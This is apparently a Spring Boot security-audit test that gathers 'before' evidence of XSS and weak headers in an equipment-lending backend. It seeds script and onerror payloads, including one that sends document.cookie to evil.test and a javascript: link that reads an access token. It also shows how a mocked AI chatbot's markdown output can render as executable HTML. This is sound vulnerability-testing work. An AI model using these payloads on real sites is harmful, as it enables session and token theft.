package com.thietbi247.backend;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.thietbi247.backend.dto.responsitory.ChatAIReponse;
import com.thietbi247.backend.entity.*;
import com.thietbi247.backend.repository.*;
import com.thietbi247.backend.scheduler.DueDateScheduler;
import com.thietbi247.backend.service.ChatAIService;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.ai.chat.client.ChatClient;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.MediaType;
import org.springframework.jdbc.core.JdbcTemplate;
import org.springframework.security.test.context.support.WithMockUser;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.context.bean.override.mockito.MockitoBean;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class Task3BeforeCaptureTest {

    @Autowired MockMvc mockMvc;
    @Autowired ObjectMapper objectMapper;
    @Autowired JdbcTemplate jdbcTemplate;
    @Autowired CategoryRepository categoryRepository;
    @Autowired DeviceRepository deviceRepository;
    @Autowired ApprovalRepository approvalRepository;
    @Autowired ErrorReportRepository errorReportRepository;

    @MockitoBean
    DueDateScheduler dueDateScheduler;

    @Test
    @WithMockUser(username = "admin", roles = {"ADMIN", "EMPLOYEE"})
    void captureBeforeEvidence() throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("====================================================================\n");
        sb.append("[BEFORE] TASK 3 SECURITY AUDIT EVIDENCE - THIETBI247 SPRING BOOT\n");
        sb.append("Timestamp: ").append(LocalDateTime.now()).append("\n");
        sb.append("Branch: feat/thuong-xss-ui-report (Unmodified Baseline)\n");
        sb.append("====================================================================\n\n");

        // 1. HTTP Security Headers
        MvcResult headersRes = mockMvc.perform(get("/api/admin/device")).andReturn();
        sb.append("--- [BEFORE-1] HTTP RESPONSE HEADERS (GET /api/admin/device) ---\n");
        sb.append("HTTP Status: ").append(headersRes.getResponse().getStatus()).append("\n");
        for (String h : headersRes.getResponse().getHeaderNames()) {
            sb.append("  ").append(h).append(": ").append(headersRes.getResponse().getHeaders(h)).append("\n");
        }
        sb.append("  Content-Security-Policy present?: ").append(headersRes.getResponse().getHeader("Content-Security-Policy") != null).append("\n");
        sb.append("  Referrer-Policy present?: ").append(headersRes.getResponse().getHeader("Referrer-Policy") != null).append("\n");
        sb.append("  Permissions-Policy present?: ").append(headersRes.getResponse().getHeader("Permissions-Policy") != null).append("\n\n");

        // 2. CORS Preflight with arbitrary/untrusted header (allowedHeader="*")
        MvcResult corsRes = mockMvc.perform(options("/api/admin/device")
                .header("Origin", "http://localhost:5173")
                .header("Access-Control-Request-Method", "POST")
                .header("Access-Control-Request-Headers", "X-Custom-Attacker-Header, Authorization"))
                .andReturn();
        sb.append("--- [BEFORE-2] CORS PREFLIGHT HEADERS (OPTIONS /api/admin/device) ---\n");
        sb.append("HTTP Status: ").append(corsRes.getResponse().getStatus()).append("\n");
        for (String h : corsRes.getResponse().getHeaderNames()) {
            sb.append("  ").append(h).append(": ").append(corsRes.getResponse().getHeaders(h)).append("\n");
        }
        sb.append("\n");

        // 3. Seed Category & Device via repo (with XSS payload in device fields too)
        Category cat = categoryRepository.save(Category.builder()
                .category_name("Laptop")
                .status(true)
                .updated_at(LocalDateTime.now())
                .build());
        Device device = deviceRepository.save(Device.builder()
                .productName("MacBook Pro <img src=x onerror=alert('XSS_DEVICE')>")
                .quantity(5)
                .status("AVAILABLE")
                .image("javascript:alert('XSS_IMG')")
                .description("<script>alert('XSS_DESC')</script> May bi nong")
                .category(cat)
                .build());

        String dueDateStr = LocalDateTime.now().plusDays(3).format(DateTimeFormatter.ofPattern("yyyy-MM-dd'T'HH:mm"));
        String borrowJson = "{\"device_id\":\"" + device.getId() + "\",\"borrowReason\":\"Muon test <script>alert(1)</script>\",\"dueDate\":\"" + dueDateStr + "\"}";
        MvcResult borrowRes = mockMvc.perform(post("/api/admin/request_borrow")
                .contentType(MediaType.APPLICATION_JSON)
                .content(borrowJson))
                .andReturn();
        JsonNode borrowNode = objectMapper.readTree(borrowRes.getResponse().getContentAsString(StandardCharsets.UTF_8));
        String rbId = borrowNode.path("data").path("id").asText();

        String approvalId = jdbcTemplate.queryForObject(
                "SELECT id FROM approval WHERE request_borrow_id = ?", String.class, rbId);
        String approveJson = "{\"id\":\"" + approvalId + "\",\"status\":\"APPROVED\"}";
        mockMvc.perform(put("/api/admin/approval")
                .contentType(MediaType.APPLICATION_JSON)
                .content(approveJson))
                .andReturn();
        jdbcTemplate.update("UPDATE approval SET status = 'APPROVED' WHERE id = ?", approvalId);

        String xssPayload = "Man hinh nhap nhay <script>alert('STORED_XSS_REPORT')</script><img src=x onerror=fetch('http://evil.test/?c='+document.cookie)>";
        String errBody = "{\"requestBorrow_id\":\"" + rbId + "\",\"description\":\"" + xssPayload.replace("\"", "\\\"") + "\"}";

        MvcResult errRes = mockMvc.perform(post("/api/admin/error_report")
                .contentType(MediaType.APPLICATION_JSON)
                .content(errBody))
                .andReturn();

        sb.append("--- [BEFORE-3] STORED XSS IN ERROR REPORT (POST /api/admin/error_report) ---\n");
        sb.append("Request Payload: ").append(errBody).append("\n");
        sb.append("HTTP Status: ").append(errRes.getResponse().getStatus()).append("\n");
        sb.append("Response Body: ").append(errRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).append("\n");
        String persistedDesc = jdbcTemplate.queryForObject("SELECT description FROM error_report LIMIT 1", String.class);
        sb.append("Persisted DB Value (error_report.description): ").append(persistedDesc).append("\n");
        sb.append("Contains raw <script> tag in DB?: ").append(persistedDesc != null && persistedDesc.contains("<script>")).append("\n");
        sb.append("Contains raw onerror handler in DB?: ").append(persistedDesc != null && persistedDesc.contains("onerror=")).append("\n\n");

        // 4. Direct XSS in ChatAIService CommonMark Markdown -> HTML rendering (consumed by dangerouslySetInnerHTML)
        ChatClient.Builder mockBuilder = Mockito.mock(ChatClient.Builder.class);
        ChatClient mockClient = Mockito.mock(ChatClient.class);
        ChatClient.ChatClientRequestSpec mockReqSpec = Mockito.mock(ChatClient.ChatClientRequestSpec.class);
        ChatClient.CallResponseSpec mockCallSpec = Mockito.mock(ChatClient.CallResponseSpec.class);
        Mockito.when(mockBuilder.build()).thenReturn(mockClient);
        Mockito.when(mockClient.prompt()).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.system(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.user(Mockito.anyString())).thenReturn(mockReqSpec);
        Mockito.when(mockReqSpec.call()).thenReturn(mockCallSpec);

        String aiMaliciousMarkdown = "Huong dan kiem tra:\n\n<img src=x onerror=\"alert('XSS_CHATBOT_EXECUTED')\">\n\n[Bam vao day de sua loi](javascript:alert(localStorage.getItem('accessToken')))";
        Mockito.when(mockCallSpec.content()).thenReturn(aiMaliciousMarkdown);

        ChatAIService chatAIService = new ChatAIService(mockBuilder);
        ChatAIReponse chatResp = chatAIService.chatImageOptional(null, "Hay lap lai chuoi xss");

        sb.append("--- [BEFORE-4] CHATBOT COMMONMARK -> HTML -> dangerouslySetInnerHTML XSS ---\n");
        sb.append("AI Raw Markdown Output:\n").append(aiMaliciousMarkdown).append("\n");
        sb.append("ChatAIService Rendered HTML (returned to ChatBotWidget.jsx line 134):\n").append(chatResp.getMessage()).append("\n");
        sb.append("Contains unescaped <img onerror=...>?: ").append(chatResp.getMessage().contains("<img src=x onerror=")).append("\n");
        sb.append("Contains executable javascript: URI?: ").append(chatResp.getMessage().contains("javascript:alert")).append("\n\n");

        // 5. Notification API & Device API raw Stored XSS payloads
        MvcResult notiRes = mockMvc.perform(get("/api/admin/notification/myinfo")).andReturn();
        sb.append("--- [BEFORE-5] NOTIFICATION & DEVICE API STORED PAYLOADS ---\n");
        sb.append("GET /api/admin/notification/myinfo Status: ").append(notiRes.getResponse().getStatus()).append("\n");
        sb.append("Notification Response: ").append(notiRes.getResponse().getContentAsString(StandardCharsets.UTF_8)).append("\n\n");

        // 6. Check Actuator / Unhandled error behavior
        MvcResult actRes = mockMvc.perform(get("/actuator/health")).andReturn();
        sb.append("--- [BEFORE-6] ACTUATOR ENDPOINT CHECK (GET /actuator/health) ---\n");
        sb.append("HTTP Status (authenticated): ").append(actRes.getResponse().getStatus()).append("\n\n");

        Path outDir = Path.of("C:\\Users\\Nguyen Thi Thuong\\Downloads\\bảo mật\\MinhChung_Task3\\Before");
        Files.createDirectories(outDir);
        Files.writeString(outDir.resolve("backend_before_evidence.txt"), sb.toString(), StandardCharsets.UTF_8);

        System.out.println(sb);
    }
}
